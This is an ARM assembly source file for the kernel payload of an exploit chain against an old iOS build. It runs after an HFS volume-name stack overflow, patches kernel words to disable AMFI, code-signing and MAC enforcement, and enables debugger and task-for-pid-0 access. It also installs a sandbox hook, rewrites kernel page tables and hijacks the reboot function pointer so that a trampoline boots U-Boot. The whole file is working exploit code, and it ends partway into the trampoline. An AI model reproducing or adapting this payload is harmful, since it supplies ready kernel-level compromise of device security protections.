/* payload.S — kernel payload body for kern_sploit (reboot handoff)
 *
 * Runs in kernel context via the HFS volume-name stack overflow:
 * PC=0x00010001 lands in start.s's wrapper, which calls this routine.
 *
 * Behavior:
 *   1. verified + published direct kernel writes: AMFI trust word,
 *      _PE_i_can_has_debugger, tfp0 access check,
 *      cs_enforcement_disable = 1, security.mac.proc_enforce = 0.
 *      Each entry carries the expected stock word; a live word matching
 *      neither stock nor the replacement is skipped (firmware guard).
 *      Text words are flushed and I-cache-invalidated after the store.
 *      NOTE: the kernel helpers only preserve r4,r5,r7 (r6, r8-r12 are
 *      scratch), so no payload state is held across a helper call in
 *      those registers — the CALL macro saves r6/r7 around every call.
 *   2. sandbox hook install (guarded, published).
 *   3. boot-request handling (struct bootreq at a link-time-fixed VA):
 *        mode 1 (arm):    IOMallocContiguous staging (16 KiB-aligned:
 *                         private L1 @ +0, trampoline @ +0x4000, images
 *                         @ +0x5000) whose physical address is accepted
 *                         from the allocator and checked arithmetically
 *                         (alignment, DRAM bounds, destination overlap —
 *                         no page-table walk); two unused TTBR1 fault slots
 *                         (L1[0x880..0x881]) are claimed to map the block
 *                         as an executable alias (AP=01,XN=0); the reboot
 *                         trampoline is copied to tramp_va with its header
 *                         slots patched; the kernel's
 *                         PE_halt_restart function-pointer global at
 *                         0x80266500 is redirected to the trampoline,
 *                         published and readback-verified (the live
 *                         handler is saved in bootreq.saved0 for the
 *                         rollback). kern_sploit then tears down the
 *                         crafted volume and calls reboot(2); the
 *                         shutdown path ends in
 *                         (*PE_halt_restart)(kPERestartCPU) = the
 *                         trampoline, which copies the images to
 *                         PA 0x09000000 / 0x0B000000 (identity-mapped),
 *                         flushes caches, turns the MMU off, and enters
 *                         U-Boot.
 *        mode 2 (disarm): restore the saved PE_halt_restart pointer
 *                         (verified; same-process only) and free the
 *                         staging block.
 *
 * Returns normally to the wrapper with SP unchanged; the wrapper then
 * restores hfs_MountHFS's frame and returns with r0 = 0x1000.
 *
 * Logging: the kernel-log breadcrumbs (IOLog, readable via dmesg) exist
 * only in DEBUG builds (-DDEBUG=1 in MARKFLAGS). A release build makes no
 * IOLog call at all; the payload's result is the bootreq status/err pair.
 */

#ifndef DEBUG
#define DEBUG 0
#endif

    .syntax unified
    .section __TEXT,__text,regular,pure_instructions
    .arm
    .p2align 2
    .globl _real_payload

    /* ---- kernel helpers (8C148, symtab + thumb flags verified) ---- */
    .set MEMCPY,        0x80068170      /* ARM   _memcpy            */
    .set KALLOC,        0x80019E2D      /* Thumb _kalloc            */
    .set FLUSH,         0x8005FD41      /* Thumb _flush_dcache(addr,len,phys) */
    .set INVAL,         0x8005FFB8      /* ARM   _invalidate_icache  */
    .set IOLOG,         0x801A6BE9      /* Thumb _IOLog              */
    .set IOMALLOCCONTIG, 0x801A70E1     /* Thumb (size, align, &pa) -> VA */
    .set IOFREECONTIG,  0x801A727D      /* Thumb (addr, size)         */

    /* ---- the reboot hook: PE_halt_restart (kernel __DATA) ---- */
    .set HALT_PTR_VA,    0x80266500     /* int (*PE_halt_restart)(type) */

    /* ---- linear alias into the kernel's own page table ----
     * The stock kernel maps its image slots linearly (PA 0x08000000 == VA
     * 0x80000000, proven for L1[0x800..0x807]) and its TTBR1 L1 table is
     * allocated in that neighbourhood, so the table is reached for the
     * alias-slot claim/release at TTBR1_PA + KVAS_OFF. */
    .set KVAS_OFF,       0x78000000

    /* ---- owned-block layout (all inside one IOMallocContiguous) ----
       stag_pa+0x0000: 16 KiB private L1  (l1_pa    = stag_pa + L1_OFF)
       stag_pa+0x4000: 4 KiB trampoline   (tramp_pa = stag_pa + TRAMP_OFF)
       stag_pa+0x5000: FIT image, then U-Boot                           */
    .set L1_OFF,         0x0000
    .set TRAMP_OFF,      0x4000
    .set IMG_OFF,        0x5000

    /* ---- dedicated TTBR1 alias: claim two UNUSED fault slots
       L1[0x880]/L1[0x881] (the live dump shows L1[0x87f..0x880] = fault)
       and map them 1 MiB section, AP=01 priv RW, C=B=1, XN=0. VA
       0x88000000 >= 0x40000000 so it is TTBR1 under TTBCR.N=2 and valid
       in every process/shutdown context; no existing kernel entry is
       touched, and no XN/W^X assumption is made.                       */
    .set ALIAS_VA,       0x88000000
    .set ALIAS_IDX0,     0x880
    .set ALIAS_IDX1,     0x881
    .set ALIAS_SECT,     0x040E         /* desc: section, AP=01, C=B=1, XN=0 */

    .set REQ_MAGIC,     0x4E37324B      /* 'K27N' */
    .set ST_DONE,       1
    .set ST_FAIL,       2
    .set ERR_ALREADY,   1
    .set ERR_SITE,      2
    .set ERR_LEN,       3
    .set ERR_ALLOC,     4
    .set ERR_VERIFY,    5

    /* struct bootreq offsets (keep in sync with kern_sploit.c) */
    .set RQ_MAGIC,   0
    .set RQ_MODE,    4
    .set RQ_UBOOT_VA,   8
    .set RQ_UBOOT_LEN, 12
    .set RQ_FIT_VA,    16
    .set RQ_FIT_LEN,   20
    .set RQ_STATUS,    24
    .set RQ_ERR,       28
    .set RQ_KMEM_VA,   32              /* staging VA  */
    .set RQ_KMEM_LEN,  36              /* total bytes */
    .set RQ_SAVED0,    40              /* saved PE_halt_restart (arm) */
    .set RQ_ARMED,     44
    .set RQ_TRACE,     48
    .set RQ_STAG_PA,   52              /* staging physical address */

    .set UBOOT_CAP,     0x00100000      /* mirrors kern_sploit.c caps */
    .set FIT_CAP,       0x00800000

/* Helper call: preserve r6/r7 (payload state) across a call and keep
 * SP 8-aligned at the interface. lr need not be saved: the payload's
 * return address lives in its own frame. The helpers themselves only
 * guarantee r4/r5/r7 (kernel memcpy is hand-written). */
.macro CALL fn
    push  {r6, r7}
    ldr   r3, =\fn
    blx   r3
    pop   {r6, r7}
.endm

/* debug: write a short tag to the kernel log (readable via dmesg).
 * DEBUG builds only (-DDEBUG=1): in a release build the macro — and with
 * it every IOLog call and breadcrumb string — compiles to nothing. */
.macro LOG msg
#if DEBUG
    ldr   r0, =\msg
    CALL  IOLOG
#endif
.endm

/* ---- payload body (ARM: needs mrc/mcr Thumb-1 cannot encode) ------- */
_real_payload:
    push {r4-r8, lr}                 /* 24-byte frame; SP stays 8-aligned */

#if DEBUG
    /* bootreq trace: one line per boot names the userspace's last stage */
    ldr   r6, =_bootreq
    ldr   r2, [r6, #RQ_TRACE]
    ldr   r1, [r6, #RQ_MODE]
    ldr   r0, =log_rq
    CALL  IOLOG
#endif

    /* --- 1. verified + published direct kernel writes --- */
    ldr   r5, =wtable
wt_loop:
    ldr   r0, [r5], #4               /* target VA */
    cmp   r0, #0
    beq   wt_done
    ldr   r1, [r5], #4               /* expected stock word */
    ldr   r2, [r5], #4               /* replacement word */
    ldr   r3, [r0]
    cmp   r3, r2
    beq   wt_next                    /* already applied */
    cmp   r3, r1
    bne   wt_next                    /* unexpected: skip, do not write */
    str   r2, [r0]
    push  {r0, r1}
    mov   r1, #4                     /* publish the word */
    mov   r2, #0
    CALL  FLUSH
    pop   {r0, r1}
    push  {r0, r1}
    mov   r1, #4
    mov   r2, #0
    CALL  INVAL
    pop   {r0, r1}
wt_next:
    b     wt_loop
wt_done:

#if DEBUG
    /* --- 1b. live-state dump (diagnostic only; clobbers r0-r4/r7, all
     * dead here — sections 2 and 3 reload every state register) --- */
    mrc   p15, 0, r0, c2, c0, 1      /* TTBR1 (kernel table) */
    ldr   r1, =0xFFFFC000
    and   r0, r0, r1
    mov   r1, r0
    ldr   r0, =log_ttbr1
    CALL  IOLOG
    mrc   p15, 0, r0, c2, c0, 2      /* TTBCR (c2,c0,2 — NOT c1,c0,2!) */
    mov   r1, r0
    ldr   r0, =log_ttbcr
    CALL  IOLOG
    mrc   p15, 0, r0, c1, c0, 0      /* SCTLR (XP, V bits) */
    mov   r1, r0
    ldr   r0, =log_sctlr
    CALL  IOLOG
    mrc   p15, 0, r0, c3, c0, 0      /* DACR (domain-0 mode) */
    mov   r1, r0
    ldr   r0, =log_dacr
    CALL  IOLOG
    mrc   p15, 0, r0, c2, c0, 1      /* L1[0x81f] through the alias */
    ldr   r1, =0xFFFFC000
    and   r0, r0, r1
    ldr   r1, =KVAS_OFF
    add   r4, r0, r1                 /* r4 = L1 alias (r4 dead here) */
    ldr   r0, =0x81F
    ldr   r2, [r4, r0, lsl #2]
    mov   r1, r0
    ldr   r0, =log_l1ent
    CALL  IOLOG
#endif

    /* --- 2. sandbox hook (guarded, published) --- */
    ldr   r0, =0x803D1B94
    ldr   r1, [r0]
    ldr   r2, =0xE59FC000
    cmp   r1, r2
    beq   sb_done                    /* already installed */
    mov   r0, #0x1000                /* _kalloc(0x1000) */
    push  {r6, r7}
    ldr   r3, =KALLOC
    blx   r3
    pop   {r6, r7}
    mov   r6, r0                     /* A */
    cmp   r6, #0
    beq   sb_done                    /* allocation failed: skip hook */

    mov   r0, r6                     /* memcpy(A, sb_hook, size) */
    ldr   r1, =_sb_hook
    ldr   r2, =(_sb_hook_end - _sb_hook)
    CALL  MEMCPY

    ldr   r4, =0xBEEFFACE            /* memfind4: two-byte steps */
    mov   r5, #0
mf_loop:
    ldr   r1, =0xFFC                 /* BOUND: last valid sentinel slot
                                         (a naive loop could write at
                                         +0x1000, past the block);
                                         0xFFC is not an ARM immediate */
    cmp   r5, r1
    bhs   mf_done                    /* not found: relocate sentinel */
    ldr   r1, [r6, r5]
    cmp   r1, r4
    beq   mf_done
    add   r5, r5, #2
    b     mf_loop
mf_done:
    ldr   r1, =0x803D1BA0            /* relocate sentinel */
    str   r1, [r6, r5]

    mov   r0, r6                     /* flush_dcache(A, 0x1000, 0) */
    mov   r1, #0x1000
    mov   r2, #0
    CALL  FLUSH

    ldr   r0, =0x803D1B94            /* trampoline rewrite */
    ldr   r1, =0xE59FC000
    str   r1, [r0]
    ldr   r1, =0xE12FFF1C
    str   r1, [r0, #4]
    add   r1, r6, #1
    str   r1, [r0, #8]

    ldr   r0, =0x803D1B94            /* publish the 12 rewritten bytes */
    mov   r1, #12
    mov   r2, #0
    CALL  FLUSH
    ldr   r0, =0x803D1B94
    mov   r1, #12
    mov   r2, #0
    CALL  INVAL

    mov   r0, r6                     /* invalidate_icache(A, 0x1000, 0) */
    mov   r1, #0x1000
    mov   r2, #0
    CALL  INVAL
sb_done:

    /* --- 3. boot request --- */
    ldr   r6, =_bootreq
    ldr   r0, [r6, #RQ_MAGIC]
    ldr   r1, =REQ_MAGIC
    cmp   r0, r1
    bne   rq_done
    ldr   r0, [r6, #RQ_MODE]
    cmp   r0, #1
    beq   rq_arm
    cmp   r0, #2
    beq   rq_disarm
    b     rq_done

rq_disarm:
    /* Restore PE_halt_restart from RQ_SAVED0. Only meaningful same-
       process (the arming process's bootreq holds the original); a
       cross-process disarm has no saved value, so it refuses rather
       than write a bogus pointer. Recovery on this path is a
       force-reboot anyway (the hook is a volatile __DATA global). */
    ldr   r1, [r6, #RQ_SAVED0]
    cmp   r1, #0
    beq   ds_verify_fail            /* nothing trustworthy to restore */
    cpsid ifa
    ldr   r0, =HALT_PTR_VA
    str   r1, [r0]
    cpsie ifa
    ldr   r0, =HALT_PTR_VA           /* publish + readback verify */
    mov   r1, #4
    mov   r2, #0
    CALL  FLUSH
    ldr   r0, =HALT_PTR_VA
    ldr   r1, [r0]
    ldr   r2, [r6, #RQ_SAVED0]
    cmp   r1, r2
    bne   ds_verify_fail
    /* release the claimed L1[0x880..0x881] alias slots (zero, clean,
       TLBIMVA both sections) BEFORE freeing the block, so no stale alias
       survives into stock iOS */
    mrc   p15, 0, r0, c2, c0, 1      /* TTBR1 */
    ldr   r1, =0xFFFFC000
    and   r0, r0, r1
    ldr   r1, =KVAS_OFF
    add   r0, r0, r1                 /* L1 table alias VA */
    mov   r2, #0
    ldr   r1, =ALIAS_IDX0
    str   r2, [r0, r1, lsl #2]
    ldr   r1, =ALIAS_IDX1
    str   r2, [r0, r1, lsl #2]
    ldr   r1, =ALIAS_IDX0
    add   r1, r0, r1, lsl #2
    mcr   p15, 0, r1, c7, c14, 1
    add   r1, r1, #4
    mcr   p15, 0, r1, c7, c14, 1
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4     /* DSB: cleaned descriptors visible before walk */
    ldr   r1, =ALIAS_VA
    mcr   p15, 0, r1, c8, c7, 1
    add   r1, r1, #0x00100000
    mcr   p15, 0, r1, c8, c7, 1
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4
    mcr   p15, 0, r1, c7, c5, 4
    /* free the staging block only if this process knows its address
       (same-process disarm); otherwise it is a documented harmless leak
       (the block dies with the next full boot) */
    ldr   r0, [r6, #RQ_KMEM_VA]
    cmp   r0, #0
    beq   ds_clear
    ldr   r1, [r6, #RQ_KMEM_LEN]
    CALL  IOFREECONTIG
ds_clear:
    mov   r0, #0
    str   r0, [r6, #RQ_KMEM_VA]
    str   r0, [r6, #RQ_KMEM_LEN]
    str   r0, [r6, #RQ_ARMED]
    str   r0, [r6, #RQ_SAVED0]      /* so a repeat disarm fails closed at once */
ds_ok:
    mov   r0, #ST_DONE
    str   r0, [r6, #RQ_STATUS]
    b     rq_done
ds_verify_fail:
    mov   r0, #ERR_VERIFY
    str   r0, [r6, #RQ_ERR]
    mov   r0, #ST_FAIL
    str   r0, [r6, #RQ_STATUS]
    b     rq_done

rq_arm:
    LOG   log_arm
    ldr   r0, [r6, #RQ_ARMED]
    cmp   r0, #0
    beq   ar_site
    mov   r0, #ERR_ALREADY
    b     ar_fail_e
ar_site:
    /* save the live PE_halt_restart pointer (a runtime value — the PMU
       kext's handler; not a compile-time constant). r4 = original, kept
       for the rollback. */
    ldr   r0, =HALT_PTR_VA
    ldr   r4, [r0]
    cmp   r4, #0
    beq   ar_bad_site                /* no handler registered: refuse */
    str   r4, [r6, #RQ_SAVED0]

    ldr   r0, [r6, #RQ_UBOOT_LEN]    /* lengths sane, word multiples */
    cmp   r0, #0
    beq   ar_bad_len
    ldr   r1, =UBOOT_CAP
    cmp   r0, r1
    bhi   ar_bad_len
    tst   r0, #3
    bne   ar_bad_len
    ldr   r0, [r6, #RQ_FIT_LEN]
    cmp   r0, #0
    beq   ar_bad_len
    ldr   r1, =FIT_CAP
    cmp   r0, r1
    bhi   ar_bad_len
    tst   r0, #3
    bne   ar_bad_len

    /* ---- contiguous staging: IOMallocContiguous(total,0x4000,&pa) -- */
    ldr   r0, [r6, #RQ_FIT_LEN]      /* total = IMG_OFF + fit + uboot */
    ldr   r1, [r6, #RQ_UBOOT_LEN]
    add   r2, r0, r1
    add   r2, r2, #IMG_OFF
    str   r2, [r6, #RQ_KMEM_LEN]     /* remembered for disarm/free */
#if DEBUG
    mov   r1, r2                     /* log the requested size */
    ldr   r0, =log_allocsize
    CALL  IOLOG
#endif
    ldr   r0, [r6, #RQ_KMEM_LEN]
    ldr   r1, =0x4000                /* 16 KiB alignment (L1 must be 16 KiB aligned) */
    add   r2, r6, #RQ_STAG_PA        /* &out_pa */
    mov   r3, #0
    str   r3, [r2]
    CALL  IOMALLOCCONTIG             /* r0 = VA, or 0 on failure */
    mov   r5, r0                     /* keep return (r5 CALL-preserved) */
#if DEBUG
    mov   r1, r5                     /* va */
    ldr   r2, [r6, #RQ_STAG_PA]      /* pa (0 if the alloc failed) */
    ldr   r0, =log_allocresult
    CALL  IOLOG                      /* "n72: alloc va=%x pa=%x" */
#endif
    mov   r0, r5
    cmp   r0, #0
    beq   ar_bad_alloc
    mov   r7, r0                     /* r7 = staging kva (CALL-preserved) */
    str   r7, [r6, #RQ_KMEM_VA]
    ldr   r4, [r6, #RQ_STAG_PA]      /* r4 = staging PA */

#if DEBUG
    mov   r1, r7                     /* log kva + pa (diagnostics) */
    ldr   r0, =log_kva
    CALL  IOLOG
    mov   r1, r4
    ldr   r0, =log_pa
    CALL  IOLOG
#endif

    /* sanity: block inside DRAM, 16 KiB-aligned (ARMv6 TTBR0 with TTBCR=0
       ignores address bits [13:0], so the L1 base must be 0x4000-aligned),
       and the WHOLE block must fit below the 0x10000000 end of DRAM */
    ldr   r1, =0x08000000
    cmp   r4, r1
    blo   ar_free_alloc
    ldr   r1, =0x10000000
    cmp   r4, r1
    bhs   ar_free_alloc
    ldr   r1, =0x3FFF                /* not an encodable ARM immediate */
    tst   r4, r1
    bne   ar_free_alloc
    ldr   r1, [r6, #RQ_KMEM_LEN]     /* stag_pa + len <= 0x10000000 */
    add   r1, r1, r4
    ldr   r2, =0x10000000
    cmp   r1, r2
    bhi   ar_free_alloc

    /* overlap guard: the staging block must not collide with either
       destination window, else the trampoline's forward copy would
       clobber its own source mid-copy. L1 + trampoline now live in this
       owned block (not 0x09F*), so the FIT window is just
       [0x09000000, 0x09000000 + fit_len). r4 = stag_pa. */
    ldr   r0, =0x09000000            /* FIT window start */
    ldr   r1, [r6, #RQ_FIT_LEN]
    add   r0, r0, r1                 /* FIT window end */
    cmp   r4, r0
    bhs   ov_ok1                     /* stag starts at/after window end */
    ldr   r1, =0x09000000            /* window start */
    ldr   r0, [r6, #RQ_KMEM_LEN]
    add   r0, r0, r4                 /* stag end */
    cmp   r0, r1
    bhi   ar_free_alloc              /* overlaps the FIT window */
ov_ok1:
    ldr   r0, [r6, #RQ_UBOOT_LEN]
    ldr   r1, =0x0B000000
    add   r0, r0, r1                 /* uboot window end */
    cmp   r4, r0
    bhs   ov_ok2                     /* stag starts at/after uboot end */
    ldr   r0, [r6, #RQ_KMEM_LEN]
    add   r0, r0, r4                 /* stag end */
    cmp   r0, r1
    bhi   ar_free_alloc              /* overlaps the uboot window */
ov_ok2:

    /* Deliberately no page-table walk: the staging PA is the allocator's
     * answer for the staging VA (IOMallocContiguous's &pa out-parameter),
     * and the arithmetic guards above decide whether that PA is usable.
     * The former single-entry walk (section/supersection/L2 decode of
     * L1[kva>>20]) re-derived the kernel's own translation by hand,
     * sampled only the block's first entry, and refused good blocks whose
     * L2 table sat outside the [0x810..0x81F] linear window. */

    /* ---- claim L1[0x880..0x881] as a dedicated executable alias for the
       owned block. Assert both slots are fault (fail closed), then map them
       as 1 MiB sections: VA 0x88000000+off -> block_base+off, AP=01 priv
       RW, C=B=1, XN=0. This removes any XN/W^X assumption on the kernel's
       linear map and does not touch any existing kernel L1 entry. r4 =
       stag_pa = l1_pa (L1_OFF==0). */
    mrc   p15, 0, r0, c2, c0, 1      /* TTBR1 */
    ldr   r1, =0xFFFFC000
    and   r0, r0, r1
    ldr   r1, =KVAS_OFF
    add   r0, r0, r1                 /* L1 table alias VA */
    ldr   r1, =ALIAS_IDX0
    ldr   r2, [r0, r1, lsl #2]       /* L1[0x880] must be fault */
    cmp   r2, #0
    bne   ar_free_alloc
    ldr   r1, =ALIAS_IDX1
    ldr   r2, [r0, r1, lsl #2]       /* L1[0x881] must be fault */
    cmp   r2, #0
    bne   ar_free_alloc
    ldr   r2, =0xFFF00000
    and   r2, r4, r2                 /* block 1 MiB base */
    ldr   r3, =ALIAS_SECT
    orr   r3, r2, r3                 /* base | 0x040E */
    ldr   r1, =ALIAS_IDX0
    str   r3, [r0, r1, lsl #2]
    ldr   r1, =0x00100000
    add   r1, r2, r1                 /* base + 1 MiB (straddle) */
    ldr   r3, =ALIAS_SECT
    orr   r3, r1, r3
    ldr   r1, =ALIAS_IDX1
    str   r3, [r0, r1, lsl #2]
    /* clean both entries by MVA, TLBIMVA both sections, DSB+ISB */
    ldr   r1, =ALIAS_IDX0
    add   r1, r0, r1, lsl #2
    mcr   p15, 0, r1, c7, c14, 1
    add   r1, r1, #4
    mcr   p15, 0, r1, c7, c14, 1
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4     /* DSB: cleaned descriptors visible before walk */
    ldr   r1, =ALIAS_VA
    mcr   p15, 0, r1, c8, c7, 1      /* TLBIMVA 0x88000000 */
    add   r1, r1, #0x00100000
    mcr   p15, 0, r1, c8, c7, 1      /* TLBIMVA 0x88100000 */
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4     /* DSB */
    mcr   p15, 0, r1, c7, c5, 4      /* ISB */
    /* l1_va = ALIAS_VA + (l1_pa & 0xFFFFF); tramp_va = l1_va + TRAMP_OFF.
       Keep tramp_va in r5 (CALL-preserved); l1_pa stays in r4. */
    ldr   r0, =ALIAS_VA
    ldr   r1, =0x000FFFFF
    and   r1, r4, r1
    add   r0, r0, r1                 /* l1_va */
    add   r5, r0, #TRAMP_OFF         /* tramp_va */
#if DEBUG
    mov   r1, r5
    ldr   r0, =log_va
    CALL  IOLOG                      /* "n72: tramp_va=%x" */
#endif

    /* ---- stage: fit -> +IMG_OFF, uboot after it ---- */
    ldr   r1, [r6, #RQ_FIT_VA]
    ldr   r2, [r6, #RQ_FIT_LEN]
    add   r0, r7, #IMG_OFF
    CALL  MEMCPY
    ldr   r1, [r6, #RQ_UBOOT_VA]
    ldr   r2, [r6, #RQ_UBOOT_LEN]
    ldr   r0, [r6, #RQ_FIT_LEN]
    add   r0, r0, r7
    add   r0, r0, #IMG_OFF
    CALL  MEMCPY
    /* ---- install the reboot trampoline at tramp_va (the claimed alias,
       which maps to owned PA tramp_pa; executable by construction) ---- */
    mov   r0, r5                     /* tramp_va */
    ldr   r1, =_reboot_tramp
    ldr   r2, =_reboot_tramp_end
    sub   r2, r2, r1
    CALL  MEMCPY

    /* patch the trampoline header: staging_pa, fit_len, uboot_len, img_off,
       l1_va, l1_pa, tramp_pa (r4 = stag_pa = l1_pa; r5 = tramp_va) */
    mov   r0, r5
    str   r4, [r0, #0x0C]           /* staging_pa = l1_pa = stag_pa */
    ldr   r1, [r6, #RQ_FIT_LEN]
    str   r1, [r0, #0x10]           /* fit_len */
    ldr   r1, [r6, #RQ_UBOOT_LEN]
    str   r1, [r0, #0x14]           /* uboot_len */
    ldr   r1, =IMG_OFF
    str   r1, [r0, #0x18]           /* img_off */
    sub   r1, r5, #TRAMP_OFF
    str   r1, [r0, #0x1C]           /* l1_va */
    str   r4, [r0, #0x20]           /* l1_pa */
    add   r1, r4, #TRAMP_OFF
    str   r1, [r0, #0x24]           /* tramp_pa */

    /* publish the staging block (images) */
    mov   r0, r7
    ldr   r1, [r6, #RQ_KMEM_LEN]
    mov   r2, #0
    CALL  FLUSH

    /* publish the trampoline copy + header at its real size (D-clean +
       I-invalidate, so every instruction and literal word reaches RAM) */
    mov   r0, r5
    ldr   r1, =(_reboot_tramp_end - _reboot_tramp)
    mov   r2, #0
    CALL  FLUSH
    mov   r0, r5
    ldr   r1, =(_reboot_tramp_end - _reboot_tramp)
    mov   r2, #0
    CALL  INVAL

    /* ---- hook PE_halt_restart -> tramp_va (r5) ---- */
    cpsid ifa
    ldr   r0, =HALT_PTR_VA
    str   r5, [r0]
    cpsie ifa

    ldr   r0, =HALT_PTR_VA          /* publish + readback verify */
    mov   r1, #4
    mov   r2, #0
    CALL  FLUSH
    ldr   r0, =HALT_PTR_VA
    ldr   r1, [r0]
    cmp   r1, r5
    bne   ar_rollback

    mov   r0, #1
    str   r0, [r6, #RQ_ARMED]
    mov   r0, #ST_DONE
    str   r0, [r6, #RQ_STATUS]
    LOG   log_armed
    b     rq_done

ar_rollback:                         /* restore the pointer, verify, free */
    cpsid ifa
    ldr   r0, =HALT_PTR_VA
    ldr   r1, [r6, #RQ_SAVED0]
    str   r1, [r0]
    cpsie ifa
    ldr   r0, =HALT_PTR_VA           /* publish + readback verify */
    mov   r1, #4
    mov   r2, #0
    CALL  FLUSH
    ldr   r0, =HALT_PTR_VA
    ldr   r1, [r0]
    ldr   r2, [r6, #RQ_SAVED0]
    cmp   r1, r2
    bne   ar_rb_stuck
    /* release the claimed L1[0x880..0x881] slots (same as disarm) */
    mrc   p15, 0, r0, c2, c0, 1
    ldr   r1, =0xFFFFC000
    and   r0, r0, r1
    ldr   r1, =KVAS_OFF
    add   r0, r0, r1
    mov   r2, #0
    ldr   r1, =ALIAS_IDX0
    str   r2, [r0, r1, lsl #2]
    ldr   r1, =ALIAS_IDX1
    str   r2, [r0, r1, lsl #2]
    ldr   r1, =ALIAS_IDX0
    add   r1, r0, r1, lsl #2
    mcr   p15, 0, r1, c7, c14, 1
    add   r1, r1, #4
    mcr   p15, 0, r1, c7, c14, 1
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4     /* DSB: cleaned descriptors visible before walk */
    ldr   r1, =ALIAS_VA
    mcr   p15, 0, r1, c8, c7, 1
    add   r1, r1, #0x00100000
    mcr   p15, 0, r1, c8, c7, 1
    mov   r1, #0
    mcr   p15, 0, r1, c7, c10, 4
    mcr   p15, 0, r1, c7, c5, 4
    mov   r0, #ERR_VERIFY
    str   r0, [r6, #RQ_ERR]
    b     ar_free_fail_e

ar_rb_stuck:                         /* restore failed: keep the block and
                                       the armed record; never free memory
                                       a live redirect targets */
    mov   r0, #1
    str   r0, [r6, #RQ_ARMED]
    mov   r0, #ERR_VERIFY
    b     ar_fail_e

ar_free_alloc:                       /* allocator result unusable: free it */
    mov   r0, r7
    ldr   r1, [r6, #RQ_KMEM_LEN]
    CALL  IOFREECONTIG
    mov   r0, #0
    str   r0, [r6, #RQ_KMEM_VA]
    str   r0, [r6, #RQ_KMEM_LEN]
    mov   r0, #ERR_ALLOC
    str   r0, [r6, #RQ_ERR]
    mov   r0, #ST_FAIL
    str   r0, [r6, #RQ_STATUS]
    b     rq_done

ar_bad_site:
    LOG   log_site
    mov   r0, #ERR_SITE
    b     ar_fail_e
ar_bad_len:
    LOG   log_len
    mov   r0, #ERR_LEN
    b     ar_fail_e
ar_bad_alloc:
    LOG   log_alloc
    mov   r0, #ERR_ALLOC
    str   r0, [r6, #RQ_ERR]
    mov   r0, #0
    str   r0, [r6, #RQ_KMEM_VA]
    str   r0, [r6, #RQ_KMEM_LEN]
    mov   r0, #ST_FAIL
    str   r0, [r6, #RQ_STATUS]
    b     rq_done
ar_free_fail_e:                      /* free the block, then fail (the
                                       caller has already set RQ_ERR) */
    mov   r0, r7
    ldr   r1, [r6, #RQ_KMEM_LEN]
    CALL  IOFREECONTIG
    mov   r0, #0
    str   r0, [r6, #RQ_KMEM_VA]
    str   r0, [r6, #RQ_KMEM_LEN]
    str   r0, [r6, #RQ_ARMED]
    mov   r0, #ST_FAIL
    str   r0, [r6, #RQ_STATUS]
    b     rq_done
ar_fail_e:
    str   r0, [r6, #RQ_ERR]
    mov   r0, #ST_FAIL
    str   r0, [r6, #RQ_STATUS]
rq_done:
    pop   {r4-r8, pc}                /* return to the wrapper */

    .align 2
wtable:
    /* addr, expected stock word, replacement */
    .word 0x803B508C, 0xE3A04000, 0xE3A04001   /* AMFI: mov r4,#1 */
    .word 0x801DC5D0, 0xD00B2800, 0x47702001   /* PE_i_can_has_debugger: movs r0,#1; bx lr */
    .word 0x80183E08, 0xD10B2C00, 0xE00B2C00   /* tfp0: cmp r4,#0; b */
    .word 0x8024CAC4, 0x00000000, 0x00000001   /* cs_enforcement_disable = 1 */
    .word 0x80267038, 0x00000001, 0x00000000   /* security.mac.proc_enforce = 0 */
    .word 0, 0, 0

#if DEBUG
    /* kernel-log breadcrumbs (DEBUG builds only; release builds
       carry none of these strings and make no IOLog call) */
    .align 2
log_rq:     .asciz "n72: rq mode=%x trace=%x\n"
log_ttbr1:  .asciz "n72: TTBR1=%08x\n"
log_ttbcr:  .asciz "n72: TTBCR=%08x\n"
log_sctlr:  .asciz "n72: SCTLR=%08x\n"
log_dacr:   .asciz "n72: DACR=%08x\n"
log_l1ent:  .asciz "n72: L1[%x]=%08x\n"
log_kva:    .asciz "n72: staging kva=%08x\n"
log_pa:     .asciz "n72: staging pa=%08x\n"
log_arm:    .asciz "n72: arm\n"
log_armed:  .asciz "n72: armed\n"
log_site:   .asciz "n72: site\n"
log_len:    .asciz "n72: len\n"
log_alloc:  .asciz "n72: alloc\n"
log_allocsize:   .asciz "n72: alloc size=%08x\n"
log_allocresult: .asciz "n72: alloc va=%x pa=%x\n"
log_va:     .asciz "n72: tramp_va=%08x\n"
#endif

/* ---- reboot trampoline (copied to the claimed TTBR1 alias
 * 0x88000000-based tramp_va, which maps to owned PA tramp_pa; runs at the
 * END of the kernel shutdown, entered via
 * (*PE_halt_restart)(kPERestartCPU)) ----
 * Entry state: ARM state, IRQ/FIQ masked (cpsid ifa), the kernel's page
 * tables still live, and L1[0x880..0x881] claimed by the arm path to map
 * the whole owned block (AP=01 priv RW, C=B=1, XN=0). Builds its private
 * L1 at l1_va (in the owned block), populating DRAM 1:1 + the WDT device
 * section + copies of the alias sections so the PC stays valid across the
 * TTBR0/TTBCR=0/TLBIALL switch, reads its patched header, copies the staged
 * images to the fixed physical windows (identity-mapped, cached), then turns
 * the MMU off (SCTLR M/C/Z/I/U off, A on, V=0, XP=0) before entering U-Boot.
 * Exit contract (iBSS `go`): r0-r3 = 0, low vectors (V=0), AP bits
 * interpreted with XP=0. Position independent: only PC-relative data. */
    .arm
    /* Flush the caller's pending literal pool HERE, before the trampoline,
       so the ARM path's literals are not emitted inside
       _reboot_tramp.._reboot_tramp_end (which the MEMCPY copies and the
       flush/inval range covers). */
    .pool
    .p2align 2
    .globl _reboot_tramp
_reboot_tramp:
    cpsid ifa
    b     tr_main
    .p2align 2
    .word 0x4E37324B                /* +0x08 magic */
    .word 0                         /* +0x0C staging_pa (patched) */
    .word 0                         /* +0x10 fit_len (patched) */
    .word 0                         /* +0x14 uboot_len (patched) */
    .word 0                         /* +0x18 img_off (patched) */
    .word 0                         /* +0x1C l1_va (patched) */
    .word 0                         /* +0x20 l1_pa (patched) */
    .word 0                         /* +0x24 tramp_pa (patched) */
tr_main:
    /* header: l1_va -> r12, l1_pa -> r4, tramp_pa -> r5 */
    adr   r0, _reboot_tramp
    ldr   r12, [r0, #0x1C]          /* l1_va (alias 0x880xxxxx, owned) */
    ldr   r4,  [r0, #0x20]          /* l1_pa (physical, owned) */
    ldr   r5,  [r0, #0x24]          /* tramp_pa (physical, owned) */

